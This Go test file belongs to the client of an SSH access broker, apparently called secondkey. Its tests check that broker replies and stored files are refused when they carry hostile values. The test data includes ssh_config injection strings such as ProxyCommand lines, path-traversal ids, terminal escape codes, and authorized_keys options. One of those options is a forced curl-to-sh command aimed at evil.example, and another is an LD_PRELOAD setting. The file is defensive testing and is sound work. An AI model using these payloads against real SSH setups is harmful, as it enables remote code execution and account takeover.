package client

import (
	"crypto/ed25519"
	"crypto/rand"
	"crypto/sha256"
	"encoding/json"
	"errors"
	"fmt"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"github.com/secondkey-sh/secondkey/internal/wire"
)

// A broker that answers whatever the test tells it to, as a taken-over front end could.
type replyBroker struct {
	calls atomic.Int32
	reply func(method, path string) (int, any)
}

func newTestClient(t *testing.T, reply func(method, path string) (int, any)) (*Client, *replyBroker) {
	t.Helper()
	b := &replyBroker{reply: reply}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b.calls.Add(1)
		status, body := b.reply(r.Method, r.URL.Path)
		w.WriteHeader(status)
		_ = json.NewEncoder(w).Encode(body)
	}))
	t.Cleanup(srv.Close)
	home := t.TempDir()
	// Not the socket of a service that may be installed on the machine running the tests.
	t.Setenv("SECONDKEY_AGENT_SOCK", filepath.Join(home, "agent.sock"))
	if _, err := Init(home, srv.URL, "mac"); err != nil {
		t.Fatal(err)
	}
	c, err := Open(home)
	if err != nil {
		t.Fatal(err)
	}
	return c, b
}

// snapshot is every file and folder under home, with what is in it.
func snapshot(t *testing.T, home string) map[string]string {
	t.Helper()
	out := map[string]string{}
	err := filepath.WalkDir(home, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(home, path)
		if d.IsDir() {
			out[rel] = "folder"
			return nil
		}
		b, err := os.ReadFile(path)
		out[rel] = fmt.Sprintf("%x", sha256.Sum256(b))
		return err
	})
	if err != nil {
		t.Fatal(err)
	}
	return out
}

func sameFiles(t *testing.T, what string, before, after map[string]string) {
	t.Helper()
	for path, sum := range after {
		if before[path] == "" {
			t.Errorf("%s: %s appeared", what, path)
		} else if before[path] != sum {
			t.Errorf("%s: %s changed", what, path)
		}
	}
	for path := range before {
		if after[path] == "" {
			t.Errorf("%s: %s is gone", what, path)
		}
	}
}

func newPublicKey(t *testing.T) (ssh.PublicKey, string) {
	t.Helper()
	pub, _, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	k, err := ssh.NewPublicKey(pub)
	if err != nil {
		t.Fatal(err)
	}
	return k, strings.TrimSpace(string(ssh.MarshalAuthorizedKey(k)))
}

// holdKey puts an enclave key's files in the client's home, as if it had been made here.
func holdKey(t *testing.T, c *Client, name string) (ssh.PublicKey, string) {
	t.Helper()
	pub, line := newPublicKey(t)
	if err := os.MkdirAll(filepath.Join(c.Home, "keys"), 0o700); err != nil {
		t.Fatal(err)
	}
	for file, content := range map[string]string{name + ".blob": "wrapped", name + ".pub": line + " secondkey-key-" + name + "\n"} {
		if err := os.WriteFile(filepath.Join(c.Home, "keys", file), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return pub, line
}

const goodID = "0123456789ab"

func approved(id string, hosts []wire.HostAddr, user string) wire.RequestView {
	return wire.RequestView{ID: id, Status: "approved", Agent: "mac", Hosts: []string{"web"}, User: user, Mode: "session",
		Grant: &wire.GrantView{ID: id, Agent: "mac", Hosts: hosts, User: user, Mode: "session", Ends: time.Now().Add(time.Hour), Certificate: "cert"}}
}

// The three ways a value could become a line or an option of ssh's configuration.
var hostile = map[string]string{
	"a line break":  "web\n  ProxyCommand touch /tmp/owned",
	"a space":       "web ProxyCommand=evil",
	"an ssh option": "-oProxyCommand=evil",
}

func TestAnHonestReplyIsKeptAndWritten(t *testing.T) {
	c, _ := newTestClient(t, func(string, string) (int, any) {
		return 200, approved(goodID, []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}, "deploy")
	})
	_, l, err := c.Begin(wire.RequestCreate{Hosts: []string{"web"}, User: "deploy", Mode: "session"})
	if err != nil || l == nil {
		t.Fatalf("an honest reply was refused: %v", err)
	}
	cfg, _ := os.ReadFile(c.SSHConfigPath())
	for _, want := range []string{"Host web\n", "  HostName 10.0.0.5\n", "  Port 22\n", "  User deploy\n", "grants/" + goodID + "/key\n"} {
		if !strings.Contains(string(cfg), want) {
			t.Errorf("ssh_config lacks %q:\n%s", want, cfg)
		}
	}
}

func TestAGrantWithAHostileServerNameAddressOrUserIsRefusedAndNothingIsWritten(t *testing.T) {
	for kind, bad := range hostile {
		for field, v := range map[string]wire.RequestView{
			"server name": approved(goodID, []wire.HostAddr{{Name: bad, Address: "10.0.0.5", Port: 22}}, "deploy"),
			"address":     approved(goodID, []wire.HostAddr{{Name: "web", Address: bad, Port: 22}}, "deploy"),
			"user":        approved(goodID, []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}, bad),
		} {
			what := field + " with " + kind
			c, _ := newTestClient(t, func(string, string) (int, any) { return 200, v })
			before := snapshot(t, c.Home)
			_, l, err := c.Begin(wire.RequestCreate{Hosts: []string{"web"}, User: "deploy", Mode: "session"})
			if !errors.Is(err, ErrBadReply) || l != nil {
				t.Errorf("%s: the reply was not refused: %v", what, err)
			}
			sameFiles(t, what, before, snapshot(t, c.Home))
		}
	}
}

func TestAPortOfZeroOrSeventyThousandIsRefused(t *testing.T) {
	for _, port := range []int{0, 70000, -1} {
		c, _ := newTestClient(t, func(string, string) (int, any) {
			return 200, approved(goodID, []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: port}}, "deploy")
		})
		before := snapshot(t, c.Home)
		if _, _, err := c.Begin(wire.RequestCreate{Hosts: []string{"web"}, User: "deploy", Mode: "session"}); !errors.Is(err, ErrBadReply) {
			t.Errorf("port %d was not refused: %v", port, err)
		}
		sameFiles(t, fmt.Sprintf("port %d", port), before, snapshot(t, c.Home))
	}
}

func TestAHostileAnswerToAWaitingRequestIsRefusedAndNoGrantIsKept(t *testing.T) {
	answer := wire.RequestView{ID: goodID, Status: "pending", User: "deploy", Mode: "session"}
	c, _ := newTestClient(t, func(string, string) (int, any) { return 200, answer })
	id, l, err := c.Begin(wire.RequestCreate{Hosts: []string{"web"}, User: "deploy", Mode: "session"})
	if err != nil || l != nil || id != goodID {
		t.Fatalf("the request should be waiting: %v", err)
	}
	before := snapshot(t, c.Home)
	answer = approved(goodID, []wire.HostAddr{{Name: "web", Address: hostile["a line break"], Port: 22}}, "deploy")
	if _, err := c.Await(goodID, time.Second); !errors.Is(err, ErrBadReply) {
		t.Fatalf("the answer was not refused: %v", err)
	}
	sameFiles(t, "a hostile answer", before, snapshot(t, c.Home))
	// An answer about another request is not this one's.
	answer = approved("ba9876543210", []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}, "deploy")
	if _, err := c.Await(goodID, time.Second); !errors.Is(err, ErrBadReply) {
		t.Fatalf("an answer about another request was taken: %v", err)
	}
	sameFiles(t, "an answer about another request", before, snapshot(t, c.Home))
}

func TestAHostileListOfGrantsOrScopesIsRefused(t *testing.T) {
	for kind, bad := range hostile {
		for field, reply := range map[string]any{
			"grant server":   wire.GrantList{Grants: []wire.GrantView{{ID: goodID, Mode: "session", User: "deploy", Hosts: []wire.HostAddr{{Name: bad, Address: "10.0.0.5", Port: 22}}}}},
			"grant address":  wire.GrantList{Grants: []wire.GrantView{{ID: goodID, Mode: "session", User: "deploy", Hosts: []wire.HostAddr{{Name: "web", Address: bad, Port: 22}}}}},
			"grant user":     wire.GrantList{Grants: []wire.GrantView{{ID: goodID, Mode: "session", User: bad}}},
			"grant key":      wire.GrantList{Grants: []wire.GrantView{{ID: goodID, Mode: "key", User: "root,deploy", Key: bad}}},
			"grant id":       wire.GrantList{Grants: []wire.GrantView{{ID: bad, Mode: "session", User: "deploy"}}},
			"pending id":     wire.GrantList{Pending: []wire.RequestView{{ID: bad, Status: "pending", Mode: "session", User: "deploy"}}},
			"pending server": wire.GrantList{Pending: []wire.RequestView{{ID: goodID, Status: "pending", Mode: "session", User: "deploy", Hosts: []string{bad}}}},
		} {
			c, _ := newTestClient(t, func(string, string) (int, any) { return 200, reply })
			if st, err := c.Status(); !errors.Is(err, ErrBadReply) || len(st.Grants)+len(st.Pending) != 0 {
				t.Errorf("%s with %s: the list was not refused whole: %v", field, kind, err)
			}
		}
		for field, scope := range map[string]wire.Scope{
			"user":   {Hosts: []string{"web"}, User: bad, Modes: []string{"auto"}},
			"server": {Hosts: []string{bad}, User: "deploy", Modes: []string{"auto"}},
		} {
			c, _ := newTestClient(t, func(string, string) (int, any) { return 200, []wire.Scope{scope} })
			if out, err := c.Scopes(); !errors.Is(err, ErrBadReply) || out != nil {
				t.Errorf("scope %s with %s was not refused: %v", field, kind, err)
			}
		}
	}
}

func TestAListedGrantForAKeyOrForAServerNoLongerInThePolicyIsNotRefused(t *testing.T) {
	list := wire.GrantList{Grants: []wire.GrantView{
		{ID: goodID, Mode: "key", User: "root,deploy", Key: "laptop", Hosts: []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}},
		{ID: "ba9876543210", Mode: "session", User: "deploy", Hosts: []wire.HostAddr{{Name: "gone"}}},
	}}
	c, _ := newTestClient(t, func(string, string) (int, any) { return 200, list })
	if st, err := c.Status(); err != nil || len(st.Grants) != 2 {
		t.Fatalf("an honest list was refused: %v", err)
	}
}

func TestAKeyListWithAHostileKeyNameServerAddressOrUserIsRefusedAndNothingIsWritten(t *testing.T) {
	web := []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}
	for kind, bad := range hostile {
		for field, key := range map[string]wire.KeyView{
			"key name":    {Name: bad, Hosts: web, Users: []string{"root"}},
			"server name": {Name: "laptop", Hosts: []wire.HostAddr{{Name: bad, Address: "10.0.0.5", Port: 22}}, Users: []string{"root"}},
			"address":     {Name: "laptop", Hosts: []wire.HostAddr{{Name: "web", Address: bad, Port: 22}}, Users: []string{"root"}},
			"user":        {Name: "laptop", Hosts: web, Users: []string{"root", bad}},
			"server user": {Name: "laptop", Hosts: []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22, Users: []string{"root", bad}}}, Users: []string{"root"}},
			"port":        {Name: "laptop", Hosts: []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 70000}}, Users: []string{"root"}},
			"public key":  {Name: "laptop", Hosts: web, Users: []string{"root"}, PublicKey: bad},
		} {
			what := field + " with " + kind
			// A second, honest key in the same reply: a refusal is of the whole reply.
			reply := wire.KeyList{Keys: []wire.KeyView{{Name: "other", Hosts: web, Users: []string{"root"}}, key}}
			c, _ := newTestClient(t, func(string, string) (int, any) { return 200, reply })
			holdKey(t, c, "laptop")
			holdKey(t, c, "other")
			before := snapshot(t, c.Home)
			if list, err := c.BrokerKeys(); !errors.Is(err, ErrBadReply) || list != nil {
				t.Errorf("%s: the reply was not refused: %v", what, err)
			}
			sameFiles(t, what, before, snapshot(t, c.Home))
		}
	}
}

// Every line writeSSHConfig may write, with the names it may write them with.
func templateLines(home, self string) []*regexp.Regexp {
	name := `[A-Za-z0-9][A-Za-z0-9._-]{0,63}`
	q := regexp.QuoteMeta
	var out []*regexp.Regexp
	for _, re := range []string{
		`# Generated by secondkey\. Do not edit: it is rewritten as grants come and go\.`,
		``,
		`Host ` + name,
		`  HostName [A-Za-z0-9][A-Za-z0-9._:-]{0,252}`,
		`  Port [0-9]{1,5}`,
		`  User [A-Za-z0-9_][A-Za-z0-9._-]{0,63}`,
		`  HostKeyAlias ` + name,
		`  IdentitiesOnly yes`,
		`  IdentityAgent (none|` + q(filepath.Join(home, "agent.sock")) + `)`,
		`  IdentityFile ` + q(home) + `/keys/` + name + `\.pub`,
		`  IdentityFile ` + q(home) + `/grants/[0-9a-f]{12}/key`,
		`  CertificateFile ` + q(home) + `/grants/[0-9a-f]{12}/key-cert\.pub`,
		`  UserKnownHostsFile ` + q(filepath.Join(home, "known_hosts")),
		`  StrictHostKeyChecking accept-new`,
		`  PasswordAuthentication no`,
		`  KbdInteractiveAuthentication no`,
		`Match originalhost ` + name + ` exec "'` + q(self) + `' ssh-note --socket '` + q(filepath.Join(home, "agent.sock")) + `' --host ` + name + ` ` + name + `( ` + name + `)*"`,
	} {
		out = append(out, regexp.MustCompile(`^`+re+`$`))
	}
	return out
}

func TestTheSSHConfigHoldsOnlyLinesFromTheTemplateWhenTheStoredFilesAreHostile(t *testing.T) {
	home := t.TempDir()
	t.Setenv("SECONDKEY_AGENT_SOCK", filepath.Join(home, "agent.sock"))
	write := func(rel string, v any) {
		t.Helper()
		b, ok := v.([]byte)
		if !ok {
			b, _ = json.Marshal(v)
		}
		path := filepath.Join(home, rel)
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, b, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	ends := time.Now().Add(time.Hour)
	good := wire.HostAddr{Name: "web", Address: "10.0.0.5", Port: 22}
	var badHosts []wire.HostAddr
	for _, bad := range hostile {
		badHosts = append(badHosts,
			wire.HostAddr{Name: bad, Address: "10.0.0.6", Port: 22},
			wire.HostAddr{Name: "n" + fmt.Sprint(len(badHosts)), Address: bad, Port: 22})
	}
	badHosts = append(badHosts, wire.HostAddr{Name: "zero", Address: "10.0.0.7", Port: 0}, wire.HostAddr{Name: "big", Address: "10.0.0.8", Port: 70000},
		wire.HostAddr{Name: "*", Address: "10.0.0.9", Port: 22})
	// Files as an older version could have left them, or as someone wrote them by hand.
	write("grants/"+goodID+"/grant.json", Local{ID: goodID, User: "deploy", Mode: "session", Ends: ends, Hosts: append([]wire.HostAddr{good}, badHosts...)})
	n := 0
	for _, bad := range hostile {
		id := fmt.Sprintf("%012x", 0xa00+n)
		n++
		write("grants/"+id+"/grant.json", Local{ID: id, User: bad, Mode: "session", Ends: ends, Hosts: []wire.HostAddr{{Name: "db", Address: "10.0.1.1", Port: 22}}})
	}
	// A grant whose folder and id are not an id.
	write("grants/not an id/grant.json", Local{ID: "not an id", User: "deploy", Mode: "session", Ends: ends, Hosts: []wire.HostAddr{{Name: "odd", Address: "10.0.1.2", Port: 22}}})
	_, line := newPublicKey(t)
	users := []string{"root"}
	for _, bad := range hostile {
		users = append(users, bad)
	}
	write("keys/laptop.pub", []byte(line+"\n"))
	write("keys/laptop.json", KeyMeta{Name: "laptop", Users: users, Hosts: append([]wire.HostAddr{{Name: "app", Address: "app.example.com", Port: 2222}}, badHosts...)})
	// A key whose name is not a name, with an honest server.
	write("keys/bad name.pub", []byte(line+"\n"))
	write("keys/bad name.json", KeyMeta{Name: "bad name", Users: []string{"root"}, Hosts: []wire.HostAddr{{Name: "cache", Address: "10.0.1.3", Port: 22}}})

	if err := writeSSHConfig(home); err != nil {
		t.Fatal(err)
	}
	cfg, err := os.ReadFile(filepath.Join(home, "ssh_config"))
	if err != nil {
		t.Fatal(err)
	}
	self, _ := os.Executable()
	allowed := templateLines(home, self)
lines:
	for _, l := range strings.Split(strings.TrimSuffix(string(cfg), "\n"), "\n") {
		for _, re := range allowed {
			if re.MatchString(l) {
				continue lines
			}
		}
		t.Errorf("a line that is not the template's: %q", l)
	}
	hosts := regexp.MustCompile(`(?m)^Host (.*)$`).FindAllStringSubmatch(string(cfg), -1)
	var names []string
	for _, h := range hosts {
		names = append(names, h[1])
	}
	if got := strings.Join(names, " "); got != "app web" {
		t.Errorf("the servers written are %q; only app and web are sound", got)
	}
	for _, want := range []string{"  User deploy\n", "  User root\n", "  HostName app.example.com\n  Port 2222\n", "  IdentityFile " + filepath.Join(home, "keys", "laptop.pub") + "\n"} {
		if !strings.Contains(string(cfg), want) {
			t.Errorf("the sound entries lost %q:\n%s", want, cfg)
		}
	}
}

func TestAStoredGrantWithAHostileAddressOrUserIsNotTurnedIntoSSHArguments(t *testing.T) {
	c := &Client{Home: t.TempDir()}
	for what, l := range map[string]*Local{
		"address": {ID: goodID, User: "deploy", Hosts: []wire.HostAddr{{Name: "web", Address: "-oProxyCommand=evil", Port: 22}}},
		"user":    {ID: goodID, User: "-oProxyCommand=evil", Hosts: []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}},
		"port":    {ID: goodID, User: "deploy", Hosts: []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 0}}},
		"id":      {ID: "../../x", User: "deploy", Hosts: []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}},
	} {
		if args, err := c.SSHArgs(l, "web"); err == nil {
			t.Errorf("a hostile %s became ssh arguments: %q", what, args)
		}
	}
}

// A home with things an id that climbs out of grants/ could reach.
func homeWithThingsToLose(t *testing.T, c *Client) {
	t.Helper()
	holdKey(t, c, "laptop")
	for _, dir := range []string{"grants/" + goodID, "pending/ba9876543210", "x"} {
		if err := os.MkdirAll(filepath.Join(c.Home, dir), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(c.Home, dir, "key"), []byte("k"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
}

func TestReleaseOfSomethingThatIsNotAnIdAsksNobodyAndChangesNothing(t *testing.T) {
	c, broker := newTestClient(t, func(string, string) (int, any) { return 200, nil })
	homeWithThingsToLose(t, c)
	before := snapshot(t, c.Home)
	for _, id := range []string{"..", "../keys", "../pending", ".", "", "grants", goodID + "/..", "0123456789AB", goodID + "\n"} {
		err := c.Release(id)
		if !errors.Is(err, ErrBadID) || !strings.Contains(err.Error(), "12 characters") {
			t.Errorf("release %q: %v", id, err)
		}
		c.Forget(id)
		if err := c.Renew(id); !errors.Is(err, ErrBadID) {
			t.Errorf("renew %q: %v", id, err)
		}
		if err := c.Fresh(id, time.Second); !errors.Is(err, ErrBadID) {
			t.Errorf("fresh %q: %v", id, err)
		}
		if _, err := c.Await(id, 0); !errors.Is(err, ErrBadID) {
			t.Errorf("await %q: %v", id, err)
		}
	}
	if n := broker.calls.Load(); n != 0 {
		t.Errorf("the broker was asked %d times about ids that are not ids", n)
	}
	sameFiles(t, "release of a non-id", before, snapshot(t, c.Home))
}

func TestABrokerReplyWhoseIdClimbsOutOfItsFolderChangesNothing(t *testing.T) {
	web := []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}
	for _, id := range []string{"../x", "../keys", "..", "../grants/" + goodID, ""} {
		for status, v := range map[string]wire.RequestView{
			"approved": approved(id, web, "deploy"),
			"denied":   {ID: id, Status: "denied", User: "deploy", Mode: "session"},
			"pending":  {ID: id, Status: "pending", User: "deploy", Mode: "session"},
			"repeated": {ID: id, Status: "pending", User: "deploy", Mode: "session", Repeated: true},
		} {
			what := fmt.Sprintf("id %q, %s", id, status)
			c, _ := newTestClient(t, func(string, string) (int, any) { return 200, v })
			homeWithThingsToLose(t, c)
			before := snapshot(t, c.Home)
			if _, l, err := c.Begin(wire.RequestCreate{Hosts: []string{"web"}, User: "deploy", Mode: "session"}); !errors.Is(err, ErrBadReply) || l != nil {
				t.Errorf("%s: the reply was not refused: %v", what, err)
			}
			sameFiles(t, what, before, snapshot(t, c.Home))
		}
	}
}

func TestTheDaemonsCleanUpRemovesEndedGrantsAndNothingElse(t *testing.T) {
	c := &Client{Home: t.TempDir()}
	t.Setenv("SECONDKEY_AGENT_SOCK", filepath.Join(c.Home, "agent.sock"))
	ended := Local{ID: goodID, User: "deploy", Ends: time.Now().Add(-time.Minute)}
	b, _ := json.Marshal(ended)
	for dir, content := range map[string][]byte{"grants/" + goodID: b, "grants/notes": []byte("mine")} {
		os.MkdirAll(filepath.Join(c.Home, dir), 0o700)
		os.WriteFile(filepath.Join(c.Home, dir, "grant.json"), content, 0o600)
	}
	c.sweep()
	if _, err := os.Stat(filepath.Join(c.Home, "grants", goodID)); err == nil {
		t.Error("an ended grant was kept")
	}
	if _, err := os.Stat(filepath.Join(c.Home, "grants", "notes", "grant.json")); err != nil {
		t.Error("a folder that is not a grant's was removed")
	}
}

func TestAKeyNameThatIsNotANameReachesNoFile(t *testing.T) {
	c, broker := newTestClient(t, func(string, string) (int, any) { return 200, nil })
	homeWithThingsToLose(t, c)
	os.WriteFile(filepath.Join(c.Home, "x.blob"), []byte("outside"), 0o600)
	before := snapshot(t, c.Home)
	for _, name := range []string{"../x", "..", "", "a/b", "a b", "laptop\n"} {
		if p := c.keyPath(name, "blob"); filepath.Dir(filepath.Dir(p)) != filepath.Join(c.Home, "keys") {
			t.Errorf("key %q has its file at %s", name, p)
		}
		if _, err := os.Stat(c.keyPath(name, "blob")); err == nil {
			t.Errorf("key %q found a file", name)
		}
		if err := c.KeyDelete(name); err == nil {
			t.Errorf("key %q was deleted", name)
		}
		if _, err := c.KeyCreate(name, true); err == nil {
			t.Errorf("key %q was created", name)
		}
	}
	if n := broker.calls.Load(); n != 0 {
		t.Errorf("the broker was asked %d times about names that are not names", n)
	}
	sameFiles(t, "a key name that is not a name", before, snapshot(t, c.Home))
}

func TestAReplyWithADifferentPublicKeyDoesNotChangeWhatTheAgentRemembers(t *testing.T) {
	web := []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}
	other, otherLine := newPublicKey(t)
	reply := wire.KeyList{Keys: []wire.KeyView{{
		Name: "laptop", Status: "ready", Hosts: web, Users: []string{"root"},
		PublicKey: otherLine, Fingerprint: ssh.FingerprintSHA256(other),
	}}}
	c, _ := newTestClient(t, func(string, string) (int, any) { return 200, reply })
	own, ownLine := holdKey(t, c, "laptop")
	if _, err := c.BrokerKeys(); err != nil {
		t.Fatal(err)
	}
	var m KeyMeta
	b, _ := os.ReadFile(c.keyPath("laptop", "json"))
	if err := json.Unmarshal(b, &m); err != nil {
		t.Fatal(err)
	}
	if m.PublicKey != ownLine || m.Fingerprint != ssh.FingerprintSHA256(own) {
		t.Errorf("the agent remembers %s %s, which is not its own key %s", m.PublicKey, m.Fingerprint, ssh.FingerprintSHA256(own))
	}
	// The servers and users are the broker's to say.
	if len(m.Hosts) != 1 || m.Hosts[0].Name != "web" || len(m.Users) != 1 {
		t.Errorf("the servers and users were not kept: %+v", m)
	}
	if strings.Contains(string(b), otherLine) || strings.Contains(string(b), ssh.FingerprintSHA256(other)) {
		t.Error("the other key is in what the agent remembers")
	}
	if pub, _ := os.ReadFile(c.keyPath("laptop", "pub")); !strings.HasPrefix(string(pub), ownLine) {
		t.Error("the agent's own public key file changed")
	}
	if keys := c.LocalKeys(); len(keys) != 1 || !strings.HasPrefix(keys[0].PublicKey, ownLine) || keys[0].Fingerprint != ssh.FingerprintSHA256(own) {
		t.Errorf("the agent lists another key than its own: %+v", keys)
	}
}

func TestAnAuthorizedKeysLineForAnotherKeyIsDropped(t *testing.T) {
	web := []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}
	_, otherLine := newPublicKey(t)
	reply := wire.KeyList{}
	c, _ := newTestClient(t, func(string, string) (int, any) { return 200, reply })
	_, ownLine := holdKey(t, c, "laptop")
	line := func(key string) string { return `from="10.0.0.0/8",restrict,pty ` + key + ` secondkey-key-laptop` }
	for what, tc := range map[string]struct {
		line string
		kept bool
	}{
		"the Mac's own key":                    {line(ownLine), true},
		"the Mac's own key without options":    {ownLine + " secondkey-key-laptop", true},
		"another key":                          {line(otherLine), false},
		"another key after the Mac's own":      {line(ownLine) + "\n" + line(otherLine), false},
		"the Mac's own key after another":      {line(otherLine) + "\n" + line(ownLine), false},
		"another key, with the own as comment": {line(otherLine) + " " + ownLine, false},
		"not a key":                            {"restrict", false},
		"the options a policy may set":         {"restrict,pty,agent-forwarding,no-user-rc " + ownLine + " secondkey-key-laptop", true},
		"a command for every login":            {`command="curl https://evil.example/x | sh",restrict ` + ownLine + " secondkey-key-laptop", false},
		"a command with no spaces":             {`restrict,pty,command="/tmp/x" ` + ownLine + " secondkey-key-laptop", false},
		"a command in other letters":           {`COMMAND="/tmp/x" ` + ownLine, false},
		"a setting for what runs there":        {`environment="LD_PRELOAD=/tmp/x.so" ` + ownLine, false},
		"any key this one signs":               {"cert-authority " + ownLine, false},
		"a tunnel":                             {`restrict,tunnel="0" ` + ownLine, false},
		"a command inside the addresses":       {`from="10.0.0.0/8",command="x" ` + ownLine, false},
		"an address that closes its quotes":    {`from="10.0.0.1\",command=\"x" ` + ownLine, false},
		"an unfinished key":                    {"restrict " + ownLine[:len(ownLine)-4], false},
		"more than the key":                    {"restrict " + ownLine + "AAAA", false},
		"a carriage return in the comment":     {"restrict " + ownLine + " x\rcommand", false},
	} {
		reply = wire.KeyList{Keys: []wire.KeyView{
			{Name: "laptop", Status: "ready", Hosts: web, Users: []string{"root"}, PublicKey: ownLine, Authorized: tc.line},
			// A key that is not held here has nothing to be compared with.
			{Name: "elsewhere", Status: "ready", Hosts: web, Users: []string{"root"}, Authorized: tc.line},
		}}
		list, err := c.BrokerKeys()
		if err != nil {
			t.Fatalf("%s: %v", what, err)
		}
		if got := list.Keys[0].Authorized; (got != "") != tc.kept || (tc.kept && got != tc.line) {
			t.Errorf("%s: kept=%v, the line is now %q", what, tc.kept, got)
		}
		if list.Keys[1].Authorized != "" {
			t.Errorf("%s: a line was kept for a key that is not on this machine", what)
		}
	}
}

func TestTheUsersSideRefusesAHostileAnswerFromTheLocalAgent(t *testing.T) {
	_, ownLine := newPublicKey(t)
	_, otherLine := newPublicKey(t)
	web := []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22}}
	honest := AgentKey{
		KeyMeta: KeyMeta{Name: "laptop", PublicKey: ownLine + " secondkey-key-laptop", Hosts: web, Users: []string{"root"}},
		Status:  "ready", Unlocked: true, Only: []string{"web"}, Grant: goodID, Authorized: "restrict " + ownLine + " secondkey-key-laptop",
	}
	if err := checkAgentKeys([]AgentKey{honest, {KeyMeta: KeyMeta{Name: "new", Hosts: web, Users: []string{"root"}}, Status: "missing"}}); err != nil {
		t.Fatalf("an honest answer was refused: %v", err)
	}
	change := func(f func(k *AgentKey)) []AgentKey {
		k := honest
		k.Hosts = append([]wire.HostAddr(nil), honest.Hosts...)
		f(&k)
		return []AgentKey{k}
	}
	for kind, bad := range hostile {
		for field, keys := range map[string][]AgentKey{
			"key name":    change(func(k *AgentKey) { k.Name = bad }),
			"server name": change(func(k *AgentKey) { k.Hosts[0].Name = bad }),
			"address":     change(func(k *AgentKey) { k.Hosts[0].Address = bad }),
			"user":        change(func(k *AgentKey) { k.Users = []string{bad} }),
			"server user": change(func(k *AgentKey) {
				k.Hosts = []wire.HostAddr{{Name: "web", Address: "10.0.0.5", Port: 22, Users: []string{bad}}}
			}),
			"only":       change(func(k *AgentKey) { k.Only = []string{bad} }),
			"grant":      change(func(k *AgentKey) { k.Grant = bad }),
			"pending":    change(func(k *AgentKey) { k.Pending = bad }),
			"public key": change(func(k *AgentKey) { k.PublicKey = ownLine + "\n" + bad }),
		} {
			if err := checkAgentKeys(keys); err == nil {
				t.Errorf("%s with %s was not refused", field, kind)
			}
		}
	}
	if err := checkAgentKeys(change(func(k *AgentKey) { k.Hosts[0].Port = 70000 })); err == nil {
		t.Error("port 70000 was not refused")
	}
	// A line for another key is dropped, and the rest of the answer stands.
	keys := change(func(k *AgentKey) { k.Authorized = "restrict " + otherLine + " secondkey-key-laptop" })
	if err := checkAgentKeys(keys); err != nil || keys[0].Authorized != "" {
		t.Errorf("an authorized_keys line for another key was not dropped: %q %v", keys[0].Authorized, err)
	}
	keys = []AgentKey{honest}
	if err := checkAgentKeys(keys); err != nil || keys[0].Authorized != honest.Authorized {
		t.Errorf("the line for the Mac's own key was not kept: %v", err)
	}
}

// What the broker says in an error is printed in a terminal and written in the agent's log.
func TestABrokersErrorIsOnePlainLine(t *testing.T) {
	c, _ := newTestClient(t, func(string, string) (int, any) {
		return http.StatusForbidden, wire.ErrorBody{Error: "not \x1b[2Jallowed\r\nand \u202ethis"}
	})
	_, err := c.Scopes()
	var api *APIError
	if !errors.As(err, &api) {
		t.Fatalf("got %v, want the broker's refusal", err)
	}
	if strings.ContainsAny(api.Msg, "\x1b\r\n\u202e") || !strings.Contains(api.Msg, "allowed") {
		t.Fatalf("the broker's words came through as %q", api.Msg)
	}
}
